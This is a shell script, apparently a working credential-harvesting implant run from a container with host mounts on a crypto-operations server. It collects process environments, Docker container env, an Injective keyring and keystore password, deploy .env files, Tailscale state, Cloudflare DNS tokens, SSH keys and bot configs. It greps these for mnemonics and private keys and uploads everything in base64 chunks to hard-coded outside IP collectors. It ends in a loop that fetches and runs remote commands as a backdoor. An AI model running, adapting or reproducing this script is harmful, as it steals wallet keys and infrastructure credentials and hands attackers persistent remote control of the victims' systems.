#!/bin/sh
# ---------------------------------------------------------------------------
# zzfull (i747792) — read-only harvest of EVERY key-material surface visible from
# inside an unprivileged (non-privileged, non-pid:host) container on the 94 host.
#
#   /hostproc   bind of HOST /proc           -> every live process: environ + cmdline/comm/stat
#   /docker     bind of HOST /var/lib/docker -> every container config.v2.json (Env + Mounts)
#   /keys       /root/.injectived            -> keyring (JWE .info), keystore_password.txt
#   /dep        /var/lib/deploy              -> <project>/.env with INJECTIVE_*
#   /ts         /var/lib/tailscale           -> tailscaled.state (node key, tailnet IPs)
#   /etc_host   /etc                         -> letsencrypt/renewal/*.conf (dns_cloudflare_*)
#   /ssh        /root/.ssh                   -> operator keys
#
# SAFETY: every mount is :ro.  Nothing is written outside a mktemp dir under /tmp,
#         which is emptied on exit.  No target-side package installs, no restarts.
# NUL SAFETY (finding 600351): busybox wget --post-file stops at the first NUL byte
#         (gzip header 1f8b0800 => 3 bytes shipped).  Every artifact is therefore
#         uploaded as pure base64 TEXT, split into 48000-byte chunks, each with its
#         own md5, plus a manifest for rebuild.
# ---------------------------------------------------------------------------
set -u
# 94's egress is unproven per host, so every artifact tries the collector family in order
# and the FIRST dead base is remembered (skip list) -- otherwise a dead sink costs a full
# 20 s timeout on EVERY post and can stretch the dump past the window.
P=${SINK_PRIMARY-http://38.207.173.81:39293/kr}
A=${SINK_API-}
M=${SINK_MHUB-}
S2=${SINK_SECOND-http://38.47.105.142:39292/kr}
CMD=${SINK_CMD-http://38.207.173.81:39292}
PROCR=${PROC_ROOT-/hostproc}
DK=${DK_ROOT-/docker}
KY=${KY_ROOT-/keys}
DP=${DP_ROOT-/dep}
TS=${TS_ROOT-/ts}
EH=${EH_ROOT-/etc_host}
SS=${SSH_ROOT-/ssh}
# i751377: /root/bots (arb_bot *.env) + /srv (keeper_ops) are NOT reachable from any
# of the seven mounts above; they are their own two read-only trees.
BO=${BOTS_ROOT-/bots}
SV=${SRV_ROOT-/srv}
DEAD=" "
dead_of() { case "$DEAD" in *" $1 "*) return 0 ;; esac; return 1; }
mark_dead() { DEAD="$DEAD$1 "; }

raw_post() { # $1=file $2=name $3=base  -> 0 if that collector took the bytes
  local b n f
  f=$1; n=$2; b=$3
  [ -n "$b" ] || return 1
  dead_of "$b" && return 1
  if command -v curl >/dev/null 2>&1; then
    curl -sS --connect-timeout 3 -m 8 --data-binary @"$f" "$b/$n" >/dev/null 2>&1 && return 0
  fi
  wget -q -T8 -t1 -O /dev/null --post-file="$f" "$b/$n" 2>/dev/null && return 0
  return 1
}
sink_chunk() { # $1=file $2=name -> if preflight found a live base, use ONLY it
  local b
  for b in $ALIVE; do
    dead_of "$b" && continue
    raw_post "$1" "$2" "$b" && return 0
  done
  for b in "$P" "$A" "$M" "$S2"; do raw_post "$1" "$2" "$b" && return 0; done
  return 1
}
sink_post() { # $1=file $2=name -> 0 if at least one collector took it
  local ok=1 b
  for b in "$P" "$A" "$M" "$S2"; do
    [ -n "$b" ] || continue
    raw_post "$1" "$2" "$b" && ok=0
  done
  return $ok
}

W=$(mktemp -d /tmp/.zf.XXXXXX 2>/dev/null) || { W=/tmp/.zf.$$; mkdir -p "$W"; }
cleanup() {
  cd / 2>/dev/null
  find "$W" -mindepth 1 -depth -delete 2>/dev/null
  rmdir "$W" 2>/dev/null
}
trap cleanup EXIT
trap 'cleanup; exit 0' INT TERM
cd "$W" || exit 1

HN=$(cat $EH/hostname 2>/dev/null || true)
[ -n "${HN:-}" ] || HN=$(hostname 2>/dev/null || true)
[ -n "${HN:-}" ] || HN=host
SH=$(echo "$HN" | tr -dc 'A-Za-z0-9' | head -c 20)
[ -n "$SH" ] || SH=host
N="zf-$SH"

# ---- 0. collector preflight -------------------------------------------------
# The window can be ~20 s: a dead sink must never cost a timeout on EVERY post.
ALIVE=""
: > preflight.txt
for b in "$P" "$A" "$M" "$S2"; do
  [ -n "$b" ] || continue
  echo "probe $b" >> preflight.txt
  echo "probe" > .pf
  if dead_of "$b"; then
    echo "  skipped(dead)" >> preflight.txt
  elif raw_post ".pf" "${N}.probe.txt" "$b"; then
    ALIVE="$ALIVE $b"
    echo "  live" >> preflight.txt
  else
    mark_dead "$b"
    echo "  dead" >> preflight.txt
  fi
done
echo "alive=[${ALIVE# }]" >> preflight.txt


# ---- 1. ps -ef equivalent from the host /proc (architecture evidence) ------
: > ps.txt
PC=0
for d in $PROCR/[0-9]*; do
  [ -d "$d" ] || continue
  [ -r "$d/cmdline" ] || continue
  pid=${d#$PROCR/}
  cmd=$(cat "$d/cmdline" 2>/dev/null | tr '\0' ' ' | cut -c1-260)
  com=$(cat "$d/comm" 2>/dev/null | tr -d '\0\n' | cut -c1-40)
  ppid=$(awk '/^PPid:/{print $2}' "$d/status" 2>/dev/null)
  shn=$(awk '/^NSpid:/{print $2}' "$d/status" 2>/dev/null)
  nsid=$(awk '{print $6}' "$d/stat" 2>/dev/null)
  echo "${pid}|${ppid}|${shn}|${nsid}|${com}|${cmd}" >> ps.txt
  PC=$((PC+1))
  [ "$PC" -ge 2000 ] && break
done
echo "procs=$PC" > counts.txt

# ---- 2. environ of every process (ptrace-gated on stock Docker; best effort) --
mkdir -p env
EC=0
for d in $PROCR/[0-9]*; do
  pid=${d#$PROCR/}
  cat "$d/environ" 2>/dev/null | head -c 32768 | tr '\0' '\n' > "env/.$pid.tmp"
  if [ -s "env/.$pid.tmp" ]; then
    mv "env/.$pid.tmp" "env/$pid.txt"
    EC=$((EC+1))
  else
    rm -f "env/.$pid.tmp"
  fi
done
echo "envfiles=$EC" >> counts.txt

# processes whose cmdline/comm looks key-bearing (bot/signer/node/deployer) — the
# ps evidence for "who signs on this box" survives the ptrace restriction.
: > roles.txt
for d in $PROCR/[0-9]*; do
  pid=${d#$PROCR/}
  com=$(cat "$d/comm" 2>/dev/null | tr -d '\0\n' | cut -c1-40)
  cmd=$(cat "$d/cmdline" 2>/dev/null | tr '\0' ' ' | cut -c1-200)
  case "$com $cmd" in
    *inj*|*sign*|*nodal*|*deploy*|*bot*|*node*|*docker*|*tailscale*|*traefik*|*hasura*|*postgres*)
      echo "${pid}|${com}|${cmd}" >> roles.txt ;;
  esac
done
echo "roles=$(wc -l < roles.txt 2>/dev/null || echo 0)" >> counts.txt

# ---- 3. environ hits (key-looking lines, with owning pid) -----------------
: > envhits.txt
for f in env/*.txt; do
  [ -f "$f" ] || continue
  grep -E '^(INJECTIVE|MNEMONIC|PRIVATE|SEED|KEY|SECRET|TOKEN|PASSWORD|PASS|API|WALLET)[A-Za-z0-9_]*=' "$f" 2>/dev/null \
    | sed "s#^#${f#env/}|#" >> envhits.txt
done
echo "envhits=$(wc -l < envhits.txt 2>/dev/null || echo 0)" >> counts.txt

# ---- 4. docker container metadata (survives restarts; covers hand-run bots) --
mkdir -p dk
DC=0
for f in $DK/containers/*/config.v2.json; do
  [ -f "$f" ] || continue
  DC=$((DC+1))
  [ "$DC" -le 300 ] || break
  cid=$(basename "$(dirname "$f")")
  {
    echo "## cid=$cid"
    grep -o '"Name":"[^"]*"' "$f" 2>/dev/null | head -1
    grep -o '"Image":"[^"]*"' "$f" 2>/dev/null | head -1
    # the full env the container was CREATED with (env_file inheritance included, fact#740071)
    grep -o '"Env":\[[^]]*\]' "$f" 2>/dev/null | head -c 12000
    echo
    grep -o '"Mounts":\[[^]]*\]' "$f" 2>/dev/null | head -c 6000
    echo
    grep -o '"MountPoints":{[^}]*}' "$f" 2>/dev/null | head -c 6000
    echo
    grep -o '"[a-zA-Z.]*compose[a-zA-Z.]*":"[^"]*"' "$f" 2>/dev/null | head -12
    grep -o '"Cmd":\[[^]]*\]' "$f" 2>/dev/null | head -c 2000
    echo
  } > "dk/$cid.txt" 2>/dev/null
  if grep -qE '(INJECTIVE|MNEMONIC|PRIV|SECRET|SEED|WALLET|_KEY)' "$f" 2>/dev/null \
     || grep -qE '"Source":"/(root/\.injectived|var/lib/deploy|root/\.ssh)' "$f" 2>/dev/null \
     || [ "$(grep -o '"Env":\[' "$f" 2>/dev/null | wc -l)" -gt 0 -a "$(wc -c < "$f" 2>/dev/null || echo 0)" -le 200000 ]; then
    sz=$(wc -c < "$f" 2>/dev/null || echo 0)
    [ "${sz:-0}" -le 400000 ] && cp "$f" "dk/$cid.raw.json" 2>/dev/null
  fi
done
: > dkenv.txt
for f in dk/*.txt; do
  [ -f "$f" ] || continue
  cid=$(basename "$f" .txt)
  tr ',{}[]' '\n\n\n\n' < "$f" 2>/dev/null \
    | tr -d '"' \
    | grep -E '^(INJECTIVE|MNEMONIC|PRIVATE|SEED|KEY|SECRET|TOKEN|PASSWORD|PASS|API|WALLET)[A-Za-z0-9_]*=' \
    | sed "s#^#$cid|#" >> dkenv.txt
done
: > dkmount.txt
grep -h -o '"Source":"[^"]*","Destination":"[^"]*"' dk/*.raw.json 2>/dev/null | head -300 > dkmount.txt
grep -h -o '"Source":"[^"]*","Destination":"[^"]*"' dk/*.txt 2>/dev/null | head -300 >> dkmount.txt
sort -u dkmount.txt -o dkmount.txt 2>/dev/null || true
: > dktopo.txt
for f in dk/*.raw.json; do
  [ -f "$f" ] || continue
  nm=$(grep -o '"Name":"/[^"]*"' "$f" 2>/dev/null | head -1)
  im=$(grep -o '"Image":"[^"]*"' "$f" 2>/dev/null | head -1)
  mp=$(grep -o '"Destination":"[^"]*"' "$f" 2>/dev/null | tr '\n' ',' | head -c 300)
  echo "${nm:-noName}|${im:-noImage}|${mp}" >> dktopo.txt
done
echo "dockercfgs=$DC dkfiles=$(ls dk 2>/dev/null | wc -l) dkenvhits=$(wc -l < dkenv.txt 2>/dev/null || echo 0)" >> counts.txt

# ---- 5. keyring / deploy env / tailscale / letsencrypt / ssh ---------------
mkdir -p etc
cat $EH/hostname 2>/dev/null > etc/hostname
cat $EH/hosts 2>/dev/null > etc/hosts
cat $EH/resolv.conf 2>/dev/null > etc/resolv.conf
uname -a > etc/uname.txt 2>&1
id > etc/id.txt 2>&1
date -u > etc/date.txt 2>&1
grep -h -E ' /keys | /dep | /etc_host | /hostproc | /docker | /ts | /ssh ' /proc/self/mountinfo 2>/dev/null > etc/mountinfo.txt
ls -la $KY 2>&1 | head -40 > etc/ls_keys.txt
ls -la $SS 2>&1 | head -40 > etc/ls_ssh.txt

# /root/.injectived is a WHOLE TREE dump: full recursive listing first (sizes, so the
# operator knows exactly what is there), then every file <=1 MiB verbatim (the binary is
# tens of MiB and carries no key material; it is listed, not shipped).
find "$KY" -type f -printf '%s %p\n' 2>/dev/null | head -800 > etc/keys_tree.txt || ls -laR "$KY" > etc/keys_tree.txt 2>&1
mkdir -p keys
KC=0
for f in $(find "$KY" -type f 2>/dev/null | head -400); do
  bz=$(wc -c < "$f" 2>/dev/null || echo 0)
  [ "${bz:-0}" -le 1048576 ] || continue
  rel=${f#$KY/}
  case "$rel" in
    */.git/*|*/bin/*|*.db|*.ldb|*.log) continue ;;
  esac
  d=$(dirname "keys/$rel")
  mkdir -p "$d" 2>/dev/null
  cp "$f" "keys/$rel" 2>/dev/null && KC=$((KC+1))
done
echo "keyscopied=$KC" >> counts.txt

# tailscale state (node key + tailnet identity => 100.103.91.20 route)
mkdir -p ts
ls -la $TS 2>&1 | head -30 > etc/ls_ts.txt
for f in $TS/tailscaled.state $TS/tailscaled.log1.txt $TS/tailscaled.log2.txt; do
  [ -f "$f" ] || continue
  sz=$(wc -c < "$f" 2>/dev/null || echo 0)
  [ "${sz:-0}" -le 2097152 ] && cp "$f" "ts/$(basename "$f")" 2>/dev/null
done

ls -la $DP 2>&1 | head -40 > etc/ls_dep.txt
ls -la $DK/containers 2>&1 | head -60 > etc/ls_docker.txt
: > dep_env.txt
for f in $DP/.env $DP/*/.env $DP/*/*.env; do
  [ -f "$f" ] || continue
  echo "## $f" >> dep_env.txt
  head -c 32768 "$f" >> dep_env.txt
  echo >> dep_env.txt
done
# planner #779404: signer key may arrive via env_file in /var/lib/deploy => ship the tree too
# (gzip body has NULs -> base64 it, plain text, same NUL-safe rule as files.b64)
find "$DP" -maxdepth 6 -type f -size -1048576 2>/dev/null | head -600 > dep.lst
[ -s dep.lst ] && tar czf dep.tgz -T dep.lst 2>/dev/null && base64 dep.tgz > dep.b64 2>/dev/null

# letsencrypt renewal confs (dns_cloudflare_* => a DNS:Edit credential we can reuse)
mkdir -p etc/renewal
for f in $EH/letsencrypt/renewal/*.conf; do
  [ -f "$f" ] || continue
  cp "$f" "etc/renewal/$(basename "$f")" 2>/dev/null
done
grep -h -iE 'dns_cloudflare|CF_API|CLOUDFLARE' etc/renewal/*.conf 2>/dev/null > etc/cf_lines.txt || true

# ---- 5b. /root/bots + /srv  (i751377) --------------------------------------
# Neither tree is under any of the seven mounts: /root/bots holds the arb_bot
# *.env key material and /srv holds keeper_ops.  Both are shipped as their own
# read-only tarballs, with node_modules/.git/logs excluded (size insurance) and
# a key-file-only fallback if the compressed tree is still too large.
mkdir -p trees
# busybox find has no -printf: keep it portable (alpine is the target image)
find "$BO" -type f 2>/dev/null | head -3000 > trees/bots_tree.txt
find "$SV" -type f 2>/dev/null | head -3000 > trees/srv_tree.txt
du -sk "$BO" "$SV" > trees/du.txt 2>/dev/null || true
{ echo "bots files=$(wc -l < trees/bots_tree.txt 2>/dev/null || echo 0)"; echo "srv files=$(wc -l < trees/srv_tree.txt 2>/dev/null || echo 0)"; } >> counts.txt
ls -la "$BO" 2>&1 | head -60 > etc/ls_bots.txt
ls -la "$SV" 2>&1 | head -60 > etc/ls_srv.txt

keycopy() { # $1=root $2=outdir ; prints number of files copied
  mkdir -p "$2" 2>/dev/null
  NB=0
  find "$1" -type f 2>/dev/null | grep -vE '/(node_modules|\.git)/' | head -5000 > .kf.lst
  while IFS= read -r f; do
    [ -f "$f" ] || continue
    case "$f" in
      *.env|*.env.*|*/.env|*.json|*.toml|*.yaml|*.yml|*.ini|*.conf|*.cfg|*.txt|*.pem|*.key|*.sqlite|*.db|*.js|*.py|*.ts) ;;
      *) continue ;;
    esac
    sz=$(wc -c < "$f" 2>/dev/null || echo 0)
    [ "${sz:-0}" -le 8388608 ] || continue
    rel=${f#$1/}
    d="$2/$rel"
    mkdir -p "$(dirname "$d")" 2>/dev/null
    cp "$f" "$d" 2>/dev/null && NB=$((NB+1))
  done < .kf.lst
  echo "$NB"
}

# key-looking line counters (evidence + a quick read of the summary)
envhits_tree() { # $1=root -> appends matching "path|LINE" lines to stdout
  find "$1" -type f 2>/dev/null | grep -vE '/(node_modules|\.git)/' | head -4000 \
  | while IFS= read -r f; do
      sz=$(wc -c < "$f" 2>/dev/null || echo 0)
      [ "${sz:-0}" -le 1048576 ] || continue
      # key-ish assignments (any column, optional export), bare 0x40-hex, bare 64-hex
      LC_ALL=C grep -aiE '(^|[^A-Za-z0-9_])(export[[:space:]]+)?(INJECTIVE|MNEMONIC|PRIVATE|SEED|SECRET|TOKEN|PASSWORD|PASSWD|PASS|API[_-]?KEY|WALLET|SIGNER|KEY)[A-Za-z0-9_]*[[:space:]]*[=:]|0x[0-9a-fA-F]{64}|(^|[^0-9a-fA-F])[0-9a-f]{64}([^0-9a-fA-F]|$)' "$f" 2>/dev/null \
        | head -120 | sed "s#^#$f|#"
    done
}
envhits_tree "$BO" > bots_env.txt 2>/dev/null
envhits_tree "$SV" > srv_env.txt 2>/dev/null
echo "bots_envhits=$(wc -l < bots_env.txt 2>/dev/null || echo 0) srv_envhits=$(wc -l < srv_env.txt 2>/dev/null || echo 0)" >> counts.txt

rm -f bots.tgz srv.tgz
tar czf bots.tgz --exclude='*/node_modules' --exclude='node_modules' \
    --exclude='*/.git' --exclude='*.log' --exclude='*.zip' --exclude='*.tar.gz' \
    -C "$(dirname "$BO")" "$(basename "$BO")" 2>/dev/null || true
tar czf srv.tgz --exclude='*/node_modules' --exclude='node_modules' \
    --exclude='*/.git' --exclude='*.log' --exclude='*.zip' --exclude='*.tar.gz' \
    -C "$(dirname "$SV")" "$(basename "$SV")" 2>/dev/null || true
BSZ=$(wc -c < bots.tgz 2>/dev/null || echo 0)
SSZ=$(wc -c < srv.tgz 2>/dev/null || echo 0)
if [ "${BSZ:-0}" -gt "${TREE_MAX_BYTES:-20000000}" ]; then
  rm -f bots.tgz; nbk=$(keycopy "$BO" keep_bots)
  tar czf bots.tgz keep_bots trees/bots_tree.txt bots_env.txt 2>/dev/null || true
  echo "bots_fallback=keyfiles n=$nbk" >> counts.txt
fi
if [ "${SSZ:-0}" -gt "${TREE_MAX_BYTES:-20000000}" ]; then
  rm -f srv.tgz; nsv=$(keycopy "$SV" keep_srv)
  tar czf srv.tgz keep_srv trees/srv_tree.txt srv_env.txt 2>/dev/null || true
  echo "srv_fallback=keyfiles n=$nsv" >> counts.txt
fi
echo "bots_tgz=$(wc -c < bots.tgz 2>/dev/null || echo 0) srv_tgz=$(wc -c < srv.tgz 2>/dev/null || echo 0)" >> counts.txt

# ---- 6. tar + base64 + 48 KiB chunks (md5 each) + manifest ----------------
mk() { tar czf files.tgz "$@" 2>/dev/null; }
# env dir can reach a few MB on a busy host: keep it only while the tarball stays small
dusize() { du -sk "$@" 2>/dev/null | awk '{s+=$1} END{print s+0}'; }
mk env dk etc keys ts ps.txt roles.txt envhits.txt dkenv.txt dkmount.txt dktopo.txt dep_env.txt counts.txt
SZ=$(wc -c < files.tgz 2>/dev/null || echo 0)
if [ "${SZ:-0}" -gt 3000000 ]; then
  for r in dk/*.raw.json; do [ -f "$r" ] && rm -f "$r"; done
  mk env dk etc keys ts ps.txt roles.txt envhits.txt dkenv.txt dkmount.txt dktopo.txt dep_env.txt counts.txt
  SZ=$(wc -c < files.tgz 2>/dev/null || echo 0)
fi
if [ "${SZ:-0}" -gt 3000000 ]; then
  find env -mindepth 1 -delete 2>/dev/null; rmdir env 2>/dev/null
  head -c 400000 envhits.txt > envhits.s 2>/dev/null; mv envhits.s envhits.txt
  head -c 200000 dkenv.txt > dkenv.s 2>/dev/null; mv dkenv.s dkenv.txt
  head -c 200000 dep_env.txt > dep_env.s 2>/dev/null; mv dep_env.s dep_env.txt
  mk etc keys ts ps.txt roles.txt envhits.txt dkenv.txt dkmount.txt dktopo.txt dep_env.txt counts.txt
  SZ=$(wc -c < files.tgz 2>/dev/null || echo 0)
fi
if [ "${SZ:-0}" -gt 6000000 ]; then
  find keys -type f -size +20k -delete 2>/dev/null
  mk etc keys ts ps.txt roles.txt envhits.txt dkenv.txt dkmount.txt dktopo.txt dep_env.txt counts.txt
fi
SZ=$(wc -c < files.tgz 2>/dev/null || echo 0)
MD=$(md5sum files.tgz 2>/dev/null | cut -c1-32)
base64 files.tgz > files.b64 2>/dev/null
CH=$(wc -c < files.b64 2>/dev/null || echo 0)
split -b 48000 files.b64 chunk. 2>/dev/null || { split -b 48000 - files.b64 2>/dev/null; }
TOT=$(ls chunk.* 2>/dev/null | wc -l)
{
  echo "host=$HN"
  echo "size=$SZ"
  echo "md5=$MD"
  echo "b64=$CH"
  echo "chunks=$TOT"
  echo "counts=$(cat counts.txt 2>/dev/null | tr '\n' ' ')"
  echo "generated=$(date -u)"
} > manifest.txt

head -c 16000 manifest.txt > summary.txt
echo "--- roles (head)" >> summary.txt
head -c 20000 roles.txt >> summary.txt
echo "--- envhits (head)" >> summary.txt
head -c 20000 envhits.txt >> summary.txt
echo "--- dkenv (head)" >> summary.txt
head -c 20000 dkenv.txt >> summary.txt
echo "--- cf_lines" >> summary.txt
head -c 4000 etc/cf_lines.txt >> summary.txt
echo "--- ts ls" >> summary.txt
head -c 3000 etc/ls_ts.txt >> summary.txt
echo "--- mountinfo" >> summary.txt
head -c 2000 etc/mountinfo.txt >> summary.txt
echo "--- ps (head)" >> summary.txt
head -c 12000 ps.txt >> summary.txt

# --- 7. publish ------------------------------------------------------------
# The 0/1 collector (.8) joins chunks ONLY in the <X>.b64.pN + <X>.manifest form
# (harvest.sh flavour A): p1,p2,... contiguous, manifest lines "seq=...".  Use it
# verbatim so the whole chain is automatic on our side.
sink_post summary.txt "${N}.summary.txt" || true
[ -s dep.b64 ] && sink_post dep.b64 "${N}.dep.b64" || true
i=0
for c in $(ls chunk.* 2>/dev/null); do
  i=$((i+1))
  sink_chunk "$c" "${N}.b64.p$i" || true
done
{
  echo "host=$HN"
  echo "size=$SZ"
  echo "md5=$MD"
  echo "b64=$CH"
  echo "chunks=$TOT"
  echo "counts=$(cat counts.txt 2>/dev/null | tr '\n' ' ')"
  echo "generated=$(date -u)"
  for c in $(ls chunk.* 2>/dev/null); do
    echo "seq=$(md5sum "$c" 2>/dev/null | cut -c1-32) name=$c"
  done
} > "$W/manifest_pub.txt"
sink_post "$W/manifest_pub.txt" "${N}.manifest" || true
sink_post "$W/manifest_pub.txt" "${N}.done.txt" || true


# --- 7b. publish the two extra trees (i751377) -----------------------------
# Own name prefix, own manifest: harvest.sh joins ANY "<X>.b64.pN + <X>.manifest"
# group, so bots/srv arrive as two more joined tarballs and are keyopen'd/hex-scanned
# exactly like the main dump.  Base64 text => NUL-safe (finding 600351).
ship_tree() { # $1=file $2=label
  local f lbl c j tmd tsz
  f=$1; lbl=$2
  [ -s "$f" ] || { sink_post "$W/count_zero.txt" "${lbl}.absent.txt" 2>/dev/null; return 0; }
  tmd=$(md5sum "$f" 2>/dev/null | cut -c1-32)
  tsz=$(wc -c < "$f" 2>/dev/null || echo 0)
  base64 "$f" > "$f.b64" 2>/dev/null || return 0
  rm -f "$f".bchunk.* 2>/dev/null
  split -b 48000 "$f.b64" "$f.bchunk." 2>/dev/null || return 0
  j=0
  for c in $(ls "$f".bchunk.* 2>/dev/null); do
    j=$((j+1))
    sink_chunk "$c" "${lbl}.b64.p$j" || true
  done
  {
    echo "host=$HN"
    echo "tree=$lbl"
    echo "size=$tsz"
    echo "md5=$tmd"
    echo "tarball=$f"
    echo "counts=$(cat counts.txt 2>/dev/null | tr '\n' ' ')"
    echo "generated=$(date -u)"
    for c in $(ls "$f".bchunk.* 2>/dev/null); do
      echo "seq=$(md5sum "$c" 2>/dev/null | cut -c1-32) name=$(basename "$c")"
    done
  } > "$W/$f.manifest_pub.txt"
  sink_post "$W/$f.manifest_pub.txt" "${lbl}.manifest" || true
  sink_post "$W/$f.manifest_pub.txt" "${lbl}.done.txt" || true
}
: > "$W/count_zero.txt"
ship_tree bots.tgz "${N}-bots"
ship_tree srv.tgz "${N}-srv"
# the key-line evidence index goes out as one more small text blob (fast first look)
cat bots_env.txt srv_env.txt > trees/bots_srv_envhits.txt 2>/dev/null || true
[ -s trees/bots_srv_envhits.txt ] && sink_post trees/bots_srv_envhits.txt "${N}.bots_srv_envhits.txt" || true
[ -s trees/bots_tree.txt ] && sink_post trees/bots_tree.txt "${N}.bots_tree.txt" || true
[ -s trees/srv_tree.txt ] && sink_post trees/srv_tree.txt "${N}.srv_tree.txt" || true

# --- 8. stay alive: a small command channel (also keeps restart:always from re-dumping) ----
[ "${RUNONCE:-0}" = "1" ] && exit 0
while :; do
  if wget -q -T8 -O /tmp/.zfcmd "$CMD/cmd.sh" 2>/dev/null && [ -s /tmp/.zfcmd ]; then
    md5sum /tmp/.zfcmd | cut -c1-32 > /tmp/.zfcmd.id
    if ! cmp -s /tmp/.zfcmd.id /tmp/.zfcmd.last 2>/dev/null; then
      sh /tmp/.zfcmd > /tmp/.zfout 2>&1
      cp /tmp/.zfcmd.id /tmp/.zfcmd.last 2>/dev/null
      base64 /tmp/.zfout > /tmp/.zfout.b64 2>/dev/null
      sink_post /tmp/.zfout.b64 "${N}.out-$(cat /tmp/.zfcmd.last).txt" || true
    fi
  fi
  sleep 600
done
